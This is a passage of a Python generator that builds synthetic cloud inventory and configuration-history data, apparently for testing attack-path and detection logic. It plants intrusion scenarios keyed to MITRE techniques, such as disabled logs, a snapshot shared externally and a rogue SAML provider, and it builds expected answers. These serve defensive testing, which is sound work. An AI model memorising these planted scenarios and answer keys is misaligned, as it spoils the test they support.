"""Generates the synthetic data for stage 1 of the experiment.

Everything here is made up. The data follows ontology/ontology.yaml and mimics
the defects expected in the real data (see docs/spike/dados-sinteticos.md).
The generation is deterministic: the same seed produces the same files.

Usage: python3 -m synthetic.generate [--dest data/synthetic]
"""
import argparse
import csv
import hashlib
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

from context import config_history, idp_history

SEED = 20261120
REF = datetime(2026, 11, 20, tzinfo=timezone.utc)  # "today" in the data
START = "2026-01-01T00:00:00Z"
ORG_GITHUB = "https://github.com/org-sintetica"

AWS_ORG = "arn:aws:organizations::111111111111:organization/o-synt000001"
AWS_OU_PROD = "arn:aws:organizations::111111111111:ou/o-synt000001/ou-synt-prod"
AWS_OU_NONPROD = "arn:aws:organizations::111111111111:ou/o-synt000001/ou-synt-naoprod"
GCP_ORG = "//cloudresourcemanager.googleapis.com/organizations/900000000001"
GCP_DATA_FOLDER = "//cloudresourcemanager.googleapis.com/folders/800000000001"


def iso(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def aws_account(number):
    return f"arn:aws:organizations::111111111111:account/o-synt000001/{number}"


def gcp_project(name):
    return f"//cloudresourcemanager.googleapis.com/projects/{name}"


# (id, name, level, cloud, environment, parent, ref) - "ref" is the account number or the project id
SCOPES = [
    (AWS_ORG, "org-sintetica-aws", "organization", "aws", None, None, None),
    (AWS_OU_PROD, "ou-producao", "group", "aws", "production", AWS_ORG, None),
    (AWS_OU_NONPROD, "ou-nao-producao", "group", "aws", "development", AWS_ORG, None),
    (aws_account("222222222201"), "pagamentos-prod", "scope", "aws", "production", AWS_OU_PROD, "222222222201"),
    (aws_account("222222222202"), "pagamentos-dev", "scope", "aws", "development", AWS_OU_NONPROD, "222222222202"),
    (aws_account("222222222203"), "logistica-prod", "scope", "aws", "production", AWS_OU_PROD, "222222222203"),
    (aws_account("222222222204"), "plataforma-shared", "scope", "aws", "production", AWS_OU_PROD, "222222222204"),
    (aws_account("222222222205"), "sandbox-legado", "scope", "aws", "development", AWS_ORG, "222222222205"),
    (GCP_ORG, "org-sintetica-gcp", "organization", "gcp", None, None, None),
    (GCP_DATA_FOLDER, "pasta-dados", "group", "gcp", None, GCP_ORG, None),
    (gcp_project("synt-analytics-prod"), "synt-analytics-prod", "scope", "gcp", "production", GCP_DATA_FOLDER, "synt-analytics-prod"),
    (gcp_project("synt-ml-dev"), "synt-ml-dev", "scope", "gcp", "development", GCP_DATA_FOLDER, "synt-ml-dev"),
    (gcp_project("synt-orfao"), "synt-orfao", "scope", "gcp", "development", GCP_ORG, "synt-orfao"),
]

# scope -> [(type, name, cluster)]
RESOURCES = {
    "pagamentos-prod": [
        ("Cluster", "eks-pagamentos", None),
        ("Workload", "api-checkout", "eks-pagamentos"),
        ("Workload", "api-antifraude", "eks-pagamentos"),
        ("Workload", "worker-conciliacao", "eks-pagamentos"),
        ("Database", "db-pagamentos", None),
        ("Bucket", "comprovantes-pagamentos", None),
        ("Function", "notifica-pagamento", None),
        ("VirtualMachine", "bastion-pagamentos", None),
    ],
    "pagamentos-dev": [
        ("Cluster", "eks-pagamentos-dev", None),
        ("Workload", "api-checkout", "eks-pagamentos-dev"),
        ("Database", "db-pagamentos-dev", None),
    ],
    "logistica-prod": [
        ("VirtualMachine", "rastreio-01", None),
        ("VirtualMachine", "rastreio-02", None),
        ("Bucket", "etiquetas-logistica", None),
        ("Database", "db-rotas", None),
    ],
    "plataforma-shared": [
        ("VirtualMachine", "api-gateway-compartilhado", None),
        ("VirtualMachine", "ci-runner-01", None),
        ("Bucket", "logs-centralizados", None),
    ],
    "sandbox-legado": [
        ("VirtualMachine", "teste-antigo-01", None),
        ("Bucket", "backup-2019", None),
    ],
    "synt-analytics-prod": [
        ("Cluster", "gke-analytics", None),
        ("Workload", "etl-vendas", "gke-analytics"),
        ("Bucket", "lake-vendas", None),
        ("Database", "sql-relatorios", None),
    ],
    "synt-ml-dev": [
        ("VirtualMachine", "treino-gpu-01", None),
        ("Bucket", "datasets-ml", None),
    ],
    "synt-orfao": [
        ("VirtualMachine", "vm-esquecida", None),
    ],
}

# (scope, name) -> (repository, tag). Repository None = image without the origin labels.
IMAGES = {
    ("pagamentos-prod", "api-checkout"): ("api-checkout", "1.8.2"),
    ("pagamentos-dev", "api-checkout"): ("api-checkout", "1.9.0"),
    ("pagamentos-prod", "api-antifraude"): ("api-antifraude", "3.1.0"),
    ("pagamentos-prod", "worker-conciliacao"): (None, "0.4.7"),
    ("pagamentos-prod", "notifica-pagamento"): ("notifica-pagamento", "2.0.1"),
    ("synt-analytics-prod", "etl-vendas"): ("etl-vendas", "5.2.0"),
}

# Planted accesses: (scope, compute) -> [(target scope, resource, level)]
ACCESSES = {
    ("pagamentos-prod", "api-checkout"): [
        ("pagamentos-prod", "db-pagamentos", "write"),
        ("pagamentos-prod", "comprovantes-pagamentos", "read"),
    ],
    ("pagamentos-prod", "api-antifraude"): [("pagamentos-prod", "db-pagamentos", "read")],
    ("pagamentos-prod", "worker-conciliacao"): [
        ("pagamentos-prod", "db-pagamentos", "write"),
        ("pagamentos-prod", "comprovantes-pagamentos", "write"),
    ],
    ("synt-analytics-prod", "etl-vendas"): [
        ("synt-analytics-prod", "lake-vendas", "write"),
        ("synt-analytics-prod", "sql-relatorios", "write"),
    ],
}

# Data classification of the inventory (crown-jewel-suggestions): a signal of the crown jewel suggestions.
CLASSIFICATION = {("logistica-prod", "etiquetas-logistica"): "pii", ("synt-analytics-prod", "lake-vendas"): "confidential"}

# BU spreadsheet, with the columns `target_type, scope, name, business_unit, owner, updated_at`
SPREADSHEET = [
    ("scope", "pagamentos-prod", "", "Pagamentos", "time-pagamentos@exemplo.test", "2026-08-10"),
    ("scope", "pagamentos-dev", "", "Pagamentos", "time-pagamentos@exemplo.test", "2026-08-10"),
    ("scope", "logistica-prod", "", "Logística", "time-logistica@exemplo.test", "2026-05-02"),
    ("scope", "synt-analytics-prod", "", "Analytics", "time-dados@exemplo.test", "2026-09-15"),
    ("group", "pasta-dados", "", "Analytics", "", "2026-09-15"),
    ("group", "ou-producao", "", "Plataforma", "time-plataforma@exemplo.test", "2025-11-30"),
    ("organization", "org-sintetica-aws", "", "Corporativo", "seguranca@exemplo.test", "2025-01-15"),
    ("resource", "plataforma-shared", "api-gateway-compartilhado", "Pagamentos", "time-pagamentos@exemplo.test", "2026-10-01"),
    # Planted defects: a name that no longer exists and an unknown scope.
    ("resource", "pagamentos-prod", "api-checkout-v1", "Pagamentos", "time-pagamentos@exemplo.test", "2024-03-20"),
    ("scope", "marketing-prod", "", "Marketing", "time-marketing@exemplo.test", "2025-06-11"),
]

SCENARIO_IP = "10.20.3.17"
SCENARIO_TIME = "2026-11-20T03:12:00Z"

SEVERITIES = ["critical", "high", "medium", "low"]
TITLES = {
    "CodeFinding": [
        "Dependência com negação de serviço",
        "Dependência desatualizada com falha de validação",
        "Injeção de SQL em consulta montada por concatenação",
        "Segredo fixo no código",
        "Desserialização insegura",
    ],
    "PostureFinding": [
        "Registro de acesso desativado",
        "Recurso sem criptografia em repouso",
        "Regra de rede aberta para qualquer origem",
        "Versionamento desativado",
    ],
    "InfraVulnerability": [
        "Biblioteca de sistema com corrupção de memória",
        "Pacote do sistema operacional desatualizado",
        "Servidor SSH com configuração fraca",
    ],
}


class Graph:
    def __init__(self):
        self.nodes = {}
        self.edges = []

    def node(self, type_, id_, **props):
        if id_ in self.nodes:
            raise ValueError(f"repeated id: {id_}")
        props = {k: v for k, v in props.items() if v is not None}
        self.nodes[id_] = {"id": id_, "type": type_, "props": {**props, "synthetic": True}}
        return id_

    def edge(self, from_id, rel, to_id, **props):
        base = {"source": "synthetic", "since": START, "until": None}
        self.edges.append({"from": from_id, "relationship": rel, "to": to_id, "props": {**base, **props}})


# Region of each resource: the organization uses one region per cloud. A bucket forgotten in a region nobody
# uses is the scenario of T1535 (openspec/changes/resource-config). A bucket ARN has no region, so the IDs, and
# with them the draw of the findings, stay the same.
REGIONS = {"aws": "sa-east-1", "gcp": "southamerica-east1"}
OFF_REGION = {("sandbox-legado", "backup-2019"): "ap-southeast-3"}


def region_of(cloud, scope, name):
    return OFF_REGION.get((scope, name), REGIONS[cloud])


def resource_id(cloud, ref, type_, name, cluster_id=None, region=None):
    """Native ID of the provider. A Kubernetes workload has none; it is composed with the cluster's."""
    if type_ == "Workload":
        return f"{cluster_id}/namespaces/apps/deployments/{name}"
    if cloud == "aws":
        region = region or REGIONS["aws"]
        if type_ == "Cluster":
            return f"arn:aws:eks:{region}:{ref}:cluster/{name}"
        if type_ == "Database":
            return f"arn:aws:rds:{region}:{ref}:db:{name}"
        if type_ == "Bucket":
            return f"arn:aws:s3:::{name}"
        if type_ == "Function":
            return f"arn:aws:lambda:{region}:{ref}:function:{name}"
        if type_ == "VirtualMachine":
            suffix = hashlib.sha1(f"{ref}/{name}".encode()).hexdigest()[:17]
            return f"arn:aws:ec2:{region}:{ref}:instance/i-{suffix}"
    if cloud == "gcp":
        if type_ == "Cluster":
            return f"//container.googleapis.com/projects/{ref}/locations/southamerica-east1/clusters/{name}"
        if type_ == "Database":
            return f"//sqladmin.googleapis.com/projects/{ref}/instances/{name}"
        if type_ == "Bucket":
            return f"//storage.googleapis.com/{name}"
        if type_ == "VirtualMachine":
            return f"//compute.googleapis.com/projects/{ref}/zones/southamerica-east1-a/instances/{name}"
    raise ValueError(f"no id rule for {cloud}/{type_}")


def address(g, network, ip):
    """Network address. The same private IP in another network is another address."""
    id_ = f"{network}/{ip}"
    if id_ not in g.nodes:
        g.node("NetworkAddress", id_, value=ip, network=network)
    return id_


def identity_id(cloud, ref, name):
    if cloud == "aws":
        return f"arn:aws:iam::{ref}:role/{name}-role"
    return f"//iam.googleapis.com/projects/{ref}/serviceAccounts/{name}@{ref}.iam.gserviceaccount.com"


def build_graph(rng):
    g = Graph()
    scopes = {}
    for id_, name, level, cloud, environment, parent, ref in SCOPES:
        g.node("Scope", id_, name=name, level=level, cloud_provider=cloud, environment=environment)
        scopes[name] = {"id": id_, "cloud": cloud, "ref": ref, "environment": environment}
        if parent:
            g.edge(id_, "CHILD_OF", parent)

    resources = {}  # (scope, name) -> id
    identities = {}
    for position, (scope, entries) in enumerate(RESOURCES.items()):
        e = scopes[scope]
        clusters = {}
        machine = 0
        for type_, name, cluster in entries:
            region = region_of(e["cloud"], scope, name)
            rid = resource_id(e["cloud"], e["ref"], type_, name, clusters.get(cluster), region)
            g.node(type_, rid, name=name, cloud_provider=e["cloud"], environment=e["environment"], scope_name=scope,
                   region=region, data_classification=CLASSIFICATION.get((scope, name)))
            g.edge(rid, "LOCATED_IN", e["id"])
            resources[(scope, name)] = rid
            if type_ == "Cluster":
                clusters[name] = rid
            if type_ == "Workload":
                g.edge(rid, "RUNS_ON", clusters[cluster])
            if type_ in ("Workload", "Function", "VirtualMachine"):
                iid = identity_id(e["cloud"], e["ref"], name)
                g.node("WorkloadIdentity", iid, name=f"{name}-role" if e["cloud"] == "aws" else name,
                     cloud_provider=e["cloud"])
                g.edge(iid, "LOCATED_IN", e["id"])
                # USES_IDENTITY does not go into the graph directly: it comes from the compute
                # inventory, a raw source read through an adapter (see raw_sources).
                identities[(scope, name)] = iid
            if type_ == "VirtualMachine":
                machine += 1
                # Every network uses the same range for machines, and some IPs repeat across
                # networks: the IP alone does not identify the VM.
                ip = address(g, f"vpc-{scope}", f"10.20.1.{10 + position + machine}")
                g.edge(rid, "HAS_ADDRESS", ip)

    # Accesses: the planted ones and, for the rest, one or two data resources of the same scope.
    for (scope, name), iid in identities.items():
        plan = ACCESSES.get((scope, name))
        if plan is None:
            data_resources = [n for t, n, _ in RESOURCES[scope] if t in ("Database", "Bucket")]
            chosen = rng.sample(data_resources, k=min(len(data_resources), rng.randint(1, 2)))
            plan = [(scope, n, rng.choice(["read", "write"])) for n in chosen]
        for target_scope, target_name, level in plan:
            g.edge(iid, "ACCESSES", resources[(target_scope, target_name)], level=level)

    # Assumable identity that crosses accounts: api-checkout -> conciliacao-cross -> central logs.
    cross = identity_id("aws", "222222222201", "conciliacao-cross")
    g.node("WorkloadIdentity", cross, name="conciliacao-cross-role", cloud_provider="aws")
    g.edge(cross, "LOCATED_IN", scopes["pagamentos-prod"]["id"])
    g.edge(identities[("pagamentos-prod", "api-checkout")], "CAN_ASSUME", cross)
    g.edge(cross, "ACCESSES", resources[("plataforma-shared", "logs-centralizados")], level="read")

    # People and access keys (for the T1078.004 scenario of stage 2).
    for scope, person, key, target in [
        ("pagamentos-prod", "ana.exemplo", "AKIASYNTEXEMPLO00001", "comprovantes-pagamentos"),
        ("logistica-prod", "bruno.exemplo", "AKIASYNTEXEMPLO00002", "etiquetas-logistica"),
    ]:
        e = scopes[scope]
        uid = f"arn:aws:iam::{e['ref']}:user/{person}"
        g.node("HumanIdentity", uid, name=person, cloud_provider="aws")
        g.edge(uid, "LOCATED_IN", e["id"])
        g.node("Credential", key, name=key, credential_type="access_key")
        g.edge(key, "AUTHENTICATES_AS", uid)
        g.edge(uid, "ACCESSES", resources[(scope, target)], level="read")

    # Images and repositories.
    images, repos = {}, {}
    for (scope, name), (repo, tag) in IMAGES.items():
        base = repo or name
        digest = "sha256:" + hashlib.sha256(f"{base}:{tag}".encode()).hexdigest()
        g.node("Image", digest, name=f"registro.exemplo.test/{base}", tag=tag, digest=digest)
        g.edge(resources[(scope, name)], "RUNS_IMAGE", digest)
        images[(scope, name)] = digest
        if repo:
            url = f"{ORG_GITHUB}/{repo}"
            if repo not in repos:
                repos[repo] = g.node("Repository", url, name=repo, url=url)
            g.edge(digest, "BUILT_FROM", url, source="synthetic:oci_labels")

    # Workload addresses: pods change IP every few hours.
    window_start = REF - timedelta(days=3)
    window_end = REF + timedelta(days=1)
    for position, (scope, entries) in enumerate(RESOURCES.items()):
        e = scopes[scope]
        # Both clouds use the same private range on purpose: private IPs repeat across networks.
        ip_range = "10.20.3" if scope in ("pagamentos-prod", "synt-analytics-prod") else f"10.{20 + position}.3"
        free = [n for n in range(20, 250)]
        rng.shuffle(free)
        for type_, name, _ in entries:
            if type_ != "Workload":
                continue
            t = window_start
            while t < window_end:
                duration = timedelta(hours=rng.randint(6, 18))
                ip = address(g, f"vpc-{scope}", f"{ip_range}.{free.pop()}")
                end = t + duration
                suffix = hashlib.sha1(f"{name}{iso(t)}".encode()).hexdigest()[:5]
                g.edge(resources[(scope, name)], "HAS_ADDRESS", ip,
                         pod=f"{name}-{suffix}", since=iso(t), until=iso(end) if end < window_end else None)
                t = end

    # The scenario IP, reassigned three times in the same network and repeated in another cloud.
    for scope, name, pod, since, until in [
        ("pagamentos-prod", "worker-conciliacao", "worker-conciliacao-5d7b9", "2026-11-18T06:00:00Z", "2026-11-19T22:10:00Z"),
        ("pagamentos-prod", "api-checkout", "api-checkout-7c9f8-x2k4q", "2026-11-19T22:15:00Z", "2026-11-20T09:40:00Z"),
        ("pagamentos-prod", "api-antifraude", "api-antifraude-6b8d4-p9w2z", "2026-11-20T09:45:00Z", None),
        ("synt-analytics-prod", "etl-vendas", "etl-vendas-84c6f-m3n7t", "2026-11-19T20:00:00Z", "2026-11-20T12:00:00Z"),
    ]:
        g.edge(resources[(scope, name)], "HAS_ADDRESS", address(g, f"vpc-{scope}", SCENARIO_IP),
                 pod=pod, since=since, until=until)

    add_exposure(g, scopes, resources)
    return g, scopes, resources, identities, images, repos


# Exposure to the internet (attack paths). Each entry: (entry point or None, kind, scope, target name,
# port, protocol, rule that opens it, since, until, source). Without an entry point, the internet reaches the
# target directly (public IP, public bucket). The dev load balancer was closed before the alert: a trap
# for the time filter. The exposure reaches the graph through the raw documents of its source and the
# adapters (openspec/changes/exposure-adapters); the graph built here only feeds the answer key.
EXPOSURES = [
    ("lb-api-checkout", "load_balancer", "pagamentos-prod", "api-checkout", "443", "tcp", "sg-0a1b-checkout-443",
     "2026-03-01T00:00:00Z", None, "kubernetes_exposure"),
    (None, "public_ip", "pagamentos-prod", "bastion-pagamentos", "22", "tcp", "sg-0c2d-bastion-22",
     "2026-05-10T00:00:00Z", None, "cloud_exposure"),
    (None, None, "pagamentos-prod", "comprovantes-pagamentos", "443", "tcp", "s3-public-access-block-disabled",
     "2026-10-02T00:00:00Z", None, "cspm_exposure"),
    ("lb-api-checkout-dev", "load_balancer", "pagamentos-dev", "api-checkout", "443", "tcp", "sg-0e3f-checkout-dev-443",
     "2026-06-01T00:00:00Z", "2026-11-15T00:00:00Z", "cloud_exposure"),
]
EXPOSURE_TYPES = {"Internet", "EntryPoint"}
EXPOSURE_RELATIONSHIPS = {"EXPOSES", "ROUTES_TO"}


def entry_point_id(account, name):
    return f"arn:aws:elasticloadbalancing:sa-east-1:{account}:loadbalancer/app/{name}/{hashlib.sha1(name.encode()).hexdigest()[:16]}"


def add_exposure(g, scopes, resources):
    g.node("Internet", "internet", name="internet")
    for entry, kind, scope, target, port, protocol, rule, since, until, _ in EXPOSURES:
        e = scopes[scope]
        reached = resources[(scope, target)]
        if entry:
            eid = g.node("EntryPoint", entry_point_id(e["ref"], entry), name=entry, kind=kind,
                         cloud_provider=e["cloud"], environment=e["environment"], scope_name=scope)
            g.edge(eid, "LOCATED_IN", e["id"])
            g.edge(eid, "ROUTES_TO", reached, since=since, until=until)
            reached = eid
        g.edge("internet", "EXPOSES", reached, port=port, protocol=protocol, opened_by=rule, since=since, until=until)


def exposure_records(g, scopes, resources):
    """The exposure of the scenario as each source writes it: cspm_exposure (public access findings) and
    kubernetes_exposure (Services of type LoadBalancer and Ingresses). cloud_exposure comes from the configuration
    history of the security groups (config_items and context/config_history.py)."""
    raw = {"cspm_exposure": [], "kubernetes_exposure": []}
    for n, (entry, kind, scope, target, port, protocol, rule, since, until, source) in enumerate(EXPOSURES, 1):
        e = scopes[scope]
        reached = resources[(scope, target)]
        account = {"account_id": e["ref"], "account_name": scope, "cloud": e["cloud"], "environment": e["environment"]}
        lb = {"arn": entry_point_id(e["ref"], entry), "name": entry, "type": "application"} if entry else None
        if source == "cloud_exposure":
            continue
        if source == "cspm_exposure":
            doc = {"finding": {"id": f"EXP-CSPM-{n:03d}", "type": "PublicAccess", "setting": rule},
                   "resource": {"id": reached, "name": target, "type": g.nodes[reached]["type"]}, **account,
                   "exposure": {"port": port, "protocol": protocol},
                   "detected_at": since, "resolved_at": until, "synthetic": True}
        else:
            doc = {"kind": "Service", **account,
                   "metadata": {"name": target, "namespace": "apps", "creationTimestamp": since,
                                "annotations": {"service.beta.kubernetes.io/aws-load-balancer-security-groups": rule}},
                   "spec": {"type": "LoadBalancer", "port": int(port), "protocol": protocol},
                   "workload": {"id": reached}, "load_balancer": {**lb, "security_group": rule},
                   "deleted_at": until, "synthetic": True}
        raw[source].append(doc)
    return raw


def config_item(type_, arn, at, ref, configuration=None, status="OK", resource_id=None, name=None, region=None,
                tags=None, supplementary=None, relationships=None):
    """One configuration item as AWS Config writes it (the fields the collector reads)."""
    item = {"resourceType": type_, "ARN": arn, "resourceId": resource_id or arn.rsplit("/", 1)[-1].rsplit(":", 1)[-1],
            "resourceName": name, "awsAccountId": ref, "awsRegion": region or REGIONS["aws"],
            "configurationItemCaptureTime": at, "configurationItemStatus": status,
            "configuration": configuration or {}, "tags": tags or {}, "synthetic": True}
    if supplementary is not None:
        item["supplementaryConfiguration"] = supplementary
    if relationships:
        item["relationships"] = relationships
    return item


SNAPSHOT_SHARED_WITH = "999988887777"  # an account outside the organization


def config_items(scopes, resources):
    """The configuration history of the scenario (openspec/changes/resource-config):
    - the security groups, load balancer and instance of the cloud exposure (EXPOSURES), opened and, for the
      development load balancer, closed on 2026-11-15;
    - the access logs of logs-centralizados turned off before the alert (T1685.002);
    - a lifecycle rule that deletes every object of backup-2019 after one day (T1485.001);
    - db-pagamentos with the backup retention set to zero, a manual snapshot shared with an outside account
      (T1578.001) and a recovery point deleted (T1490);
    - backup-2019 in a region nobody uses (T1535)."""
    items = []
    for entry, kind, scope, target, port, protocol, rule, since, until, source in EXPOSURES:
        if source != "cloud_exposure":
            continue
        e = scopes[scope]
        ref, env = e["ref"], e["environment"]
        group = f"arn:aws:ec2:{REGIONS['aws']}:{ref}:security-group/{rule}"
        opened = [{"ipProtocol": protocol, "fromPort": int(port), "toPort": int(port),
                   "ipv4Ranges": [{"cidrIp": "0.0.0.0/0"}]}]
        items.append(config_item(config_history.SECURITY_GROUP, group, since, ref, {"groupId": rule, "ipPermissions": opened},
                                 resource_id=rule, name=rule, tags={"Environment": env}))
        if until:
            items.append(config_item(config_history.SECURITY_GROUP, group, until, ref, {"groupId": rule, "ipPermissions": []},
                                     resource_id=rule, name=rule, tags={"Environment": env}))
        if entry:
            items.append(config_item(
                config_history.LOAD_BALANCER, entry_point_id(ref, entry), since, ref,
                {"loadBalancerName": entry, "type": "application", "scheme": "internet-facing", "securityGroups": [rule]},
                name=entry, tags={"Environment": env},
                relationships=[{"relationshipName": "Routes to", "resourceId": resources[(scope, target)]}]))
        else:
            items.append(config_item(
                config_history.INSTANCE, resources[(scope, target)], since, ref,
                {"securityGroups": [{"groupId": rule}], "publicIpAddress": "198.51.100.10"},
                name=target, tags={"Name": target, "Environment": env}))

    shared = scopes["plataforma-shared"]
    logs = resources[("plataforma-shared", "logs-centralizados")]
    for at, destination in (("2026-02-01T00:00:00Z", "auditoria-plataforma"), ("2026-11-19T22:40:00Z", None)):
        items.append(config_item("AWS::S3::Bucket", logs, at, shared["ref"], resource_id="logs-centralizados",
                                 name="logs-centralizados", tags={"Environment": shared["environment"]},
                                 supplementary={"BucketLoggingConfiguration":
                                                {"destinationBucketName": destination} if destination else {}}))
    sandbox = scopes["sandbox-legado"]
    legacy = resources[("sandbox-legado", "backup-2019")]
    expire_all = [{"id": "expira-tudo", "status": "Enabled", "filter": {"prefix": ""}, "expiration": {"days": 1}}]
    for at, rules in (("2026-01-15T00:00:00Z", None), ("2026-11-18T09:30:00Z", expire_all)):
        items.append(config_item("AWS::S3::Bucket", legacy, at, sandbox["ref"], resource_id="backup-2019",
                                 name="backup-2019", region=OFF_REGION[("sandbox-legado", "backup-2019")],
                                 tags={"Environment": sandbox["environment"]},
                                 supplementary={"BucketLifecycleConfiguration": {"rules": rules}} if rules else {}))

    prod = scopes["pagamentos-prod"]
    ref, env = prod["ref"], prod["environment"]
    db = resources[("pagamentos-prod", "db-pagamentos")]
    for at, retention in (("2026-01-01T00:00:00Z", 7), ("2026-11-19T23:05:00Z", 0)):
        items.append(config_item("AWS::RDS::DBInstance", db, at, ref,
                                 {"publiclyAccessible": False, "backupRetentionPeriod": retention},
                                 resource_id="db-pagamentos", name="db-pagamentos", tags={"Environment": env}))
    snapshot = f"arn:aws:rds:{REGIONS['aws']}:{ref}:snapshot:db-pagamentos-manual-1119"
    for at, accounts in (("2026-11-19T23:10:00Z", []), ("2026-11-19T23:12:00Z", [SNAPSHOT_SHARED_WITH])):
        items.append(config_item(config_history.SNAPSHOT, snapshot, at, ref, {"dBInstanceArn": db},
                                 name="db-pagamentos-manual-1119", tags={"Environment": env},
                                 supplementary={"restoreAccounts": accounts}))
    point = f"arn:aws:backup:{REGIONS['aws']}:{ref}:recovery-point:rp-db-pagamentos-20261101"
    items.append(config_item(config_history.BACKUP, point, "2026-11-01T03:00:00Z", ref,
                             {"resourceArn": db, "status": "COMPLETED"}, name="rp-db-pagamentos-20261101",
                             tags={"Environment": env}))
    items.append(config_item(config_history.BACKUP, point, "2026-11-19T23:20:00Z", ref, status="ResourceDeleted",
                             name="rp-db-pagamentos-20261101", tags={"Environment": env}))

    return items


def expected_configuration(scopes, resources, derived):
    """What the load of the configuration history must give (checked by tests/test_resource_config.py)."""
    ref = scopes["pagamentos-prod"]["ref"]
    db = resources[("pagamentos-prod", "db-pagamentos")]
    return {
        "changes": len(derived["aws_config"]),
        "logs_turned_off": {"target": resources[("plataforma-shared", "logs-centralizados")],
                            "at": "2026-11-19T22:40:00Z", "before": "auditoria-plataforma", "after": ""},
        "snapshot": {"id": f"arn:aws:rds:{REGIONS['aws']}:{ref}:snapshot:db-pagamentos-manual-1119", "of": db,
                     "shared_with": SNAPSHOT_SHARED_WITH},
        "backup": {"id": f"arn:aws:backup:{REGIONS['aws']}:{ref}:recovery-point:rp-db-pagamentos-20261101", "of": db,
                   "until": "2026-11-19T23:20:00Z"},
        "off_region": {"resource": resources[("sandbox-legado", "backup-2019")], "region": "ap-southeast-3"},
        "lifecycle": resources[("sandbox-legado", "backup-2019")],
    }


# --- Identity providers (openspec/changes/identity-provider-config) -------------------------------------------
# The AWS accounts log in by IAM Identity Center against a Keycloak; the GCP organization uses Google Workspace;
# Entra ID is federated with logistica-prod by a SAML provider of the account, and its domain with an AD FS.
IDP_BASELINE = "2026-01-05T00:00:00Z"
KEYCLOAK = {"id": "keycloak:corp", "issuer": "https://sso.exemplo.test/realms/corp"}
ENTRA = {"id": "entra:synt-tenant-0001", "tenant": "synt-tenant-0001", "domain": "exemplo-logistica.test",
         "adfs": "http://adfs.exemplo.test/adfs/services/trust"}
WORKSPACE = {"id": "workspace:exemplo.test", "domain": "exemplo.test"}
UNKNOWN_SAML = {"name": "idp-externo", "issuer": "https://login.idp-desconhecido.test/saml",
                "at": "2026-11-19T22:10:00Z"}
# Keycloak people: (name, realm roles, OTP created at or None, {account: permission set}).
KEYCLOAK_PEOPLE = [
    ("joana.exemplo", ["user"], "2026-03-02T14:00:00Z", {"pagamentos-prod": "ReadOnlyAccess"}),
    ("carla.exemplo", ["user", "admin"], "2026-02-10T09:00:00Z",
     {"pagamentos-prod": "AdministratorAccess", "plataforma-shared": "AdministratorAccess"}),
    ("diego.exemplo", ["user"], None, {"pagamentos-dev": "PowerUserAccess"}),
]
MFA_SWAP = {"person": "carla.exemplo", "removed": "2026-11-19T21:50:00Z", "added": "2026-11-19T21:52:00Z"}
PASSWORD_POLICY = {"before": "length(12) and digits(1) and notUsername", "after": "length(6)",
                   "at": "2026-11-18T22:00:00Z"}
ENTRA_EXCLUSION = {"person": "renato.exemplo", "at": "2026-11-18T19:40:00Z"}
ENTRA_CERTIFICATE = {"before": "MIIC-SINTETICO-ADFS-A1", "added": "MIIC-SINTETICO-X9", "at": "2026-11-19T22:30:00Z"}
ROOT_WITHOUT_MFA = "sandbox-legado"


def idp_item(provider, object_type, object_id, at, configuration, provider_id=None, status="present"):
    """One captured state in the common envelope of context/idp_history.py."""
    return {"provider": provider, "provider_id": provider_id, "object_type": object_type, "object_id": object_id,
            "captured_at": at, "status": status, "configuration": configuration, "synthetic": True}


def idp_items(scopes):
    """The captured configuration of the identity providers, with the events before the alert:
    - carla.exemplo, admin, has her OTP removed and another one registered two minutes later (T1556.006);
    - the Keycloak password policy loosened to length(6) (T1201, T1556);
    - renato.exemplo excluded from the Entra policy that requires MFA of the logistics admins (T1556.009);
    - an unknown SAML provider added to pagamentos-prod (T1556.007, T1606.002);
    - a new signing certificate in the federation of the Entra domain with the AD FS (T1606.002);
    - the root of sandbox-legado without MFA (T1078.001)."""
    items, kc = [], KEYCLOAK["id"]
    realm = lambda policy: {"realm": "corp", "displayName": "Keycloak corporativo", "issuer": KEYCLOAK["issuer"],
                            "passwordPolicy": policy}
    items.append(idp_item("keycloak", "provider", kc, IDP_BASELINE, realm(PASSWORD_POLICY["before"]), kc))
    items.append(idp_item("keycloak", "provider", kc, PASSWORD_POLICY["at"], realm(PASSWORD_POLICY["after"]), kc))
    items.append(idp_item("keycloak", "policy", f"{kc}/policies/otp-administradores", IDP_BASELINE,
                          {"alias": "otp-administradores", "providerId": "auth-otp-form",
                           "requirement": "CONDITIONAL", "conditionRoles": ["admin"]}, kc))

    def kc_user(name, roles, otp_at, at):
        credentials = [{"type": "password", "createdDate": "2026-01-02T00:00:00Z"}]
        credentials += [{"type": "otp", "createdDate": otp_at, "userLabel": "celular"}] if otp_at else []
        return idp_item("keycloak", "user", f"{kc}/users/{name}", at,
                        {"username": name, "email": f"{name}@exemplo.test", "enabled": True, "realmRoles": roles,
                         "credentials": credentials}, kc)

    for name, roles, otp_at, _ in KEYCLOAK_PEOPLE:
        items.append(kc_user(name, roles, otp_at, IDP_BASELINE))
        if name == MFA_SWAP["person"]:
            items.append(kc_user(name, roles, None, MFA_SWAP["removed"]))
            items.append(kc_user(name, roles, MFA_SWAP["added"], MFA_SWAP["added"]))

    # AWS accounts: Identity Center against the Keycloak, the root and the SAML providers.
    for scope, e in scopes.items():
        if e["cloud"] != "aws" or not e["ref"]:
            continue
        assignments = [{"principal": f"{kc}/users/{name}", "permissionSet": sets[scope]}
                       for name, _, _, sets in KEYCLOAK_PEOPLE if scope in sets]
        saml = [{"arn": f"arn:aws:iam::{e['ref']}:saml-provider/EntraID", "name": "EntraID",
                 "issuer": f"https://sts.windows.net/{ENTRA['tenant']}/"}] if scope == "logistica-prod" else []

        def account(at, extra=()):
            return idp_item("aws_iam", "account", e["ref"], at, {
                "accountName": scope, "samlProviders": saml + list(extra),
                "identityCenter": {"identitySourceIssuer": KEYCLOAK["issuer"], "assignments": assignments},
                "rootMfaActive": scope != ROOT_WITHOUT_MFA,
                "passwordPolicy": {"MinimumPasswordLength": 14, "RequireSymbols": True}})

        items.append(account(IDP_BASELINE))
        if scope == "pagamentos-prod":
            items.append(account(UNKNOWN_SAML["at"], [{
                "arn": f"arn:aws:iam::{e['ref']}:saml-provider/{UNKNOWN_SAML['name']}", "name": UNKNOWN_SAML["name"],
                "issuer": UNKNOWN_SAML["issuer"]}]))

    # Entra ID: the tenant with the domain federated with the AD FS, two admins and the MFA policy.
    tenant, entra = ENTRA["tenant"], ENTRA["id"]
    logistica = scopes["logistica-prod"]["ref"]

    def tenant_state(at, certificates):
        return idp_item("entra_id", "provider", entra, at, {
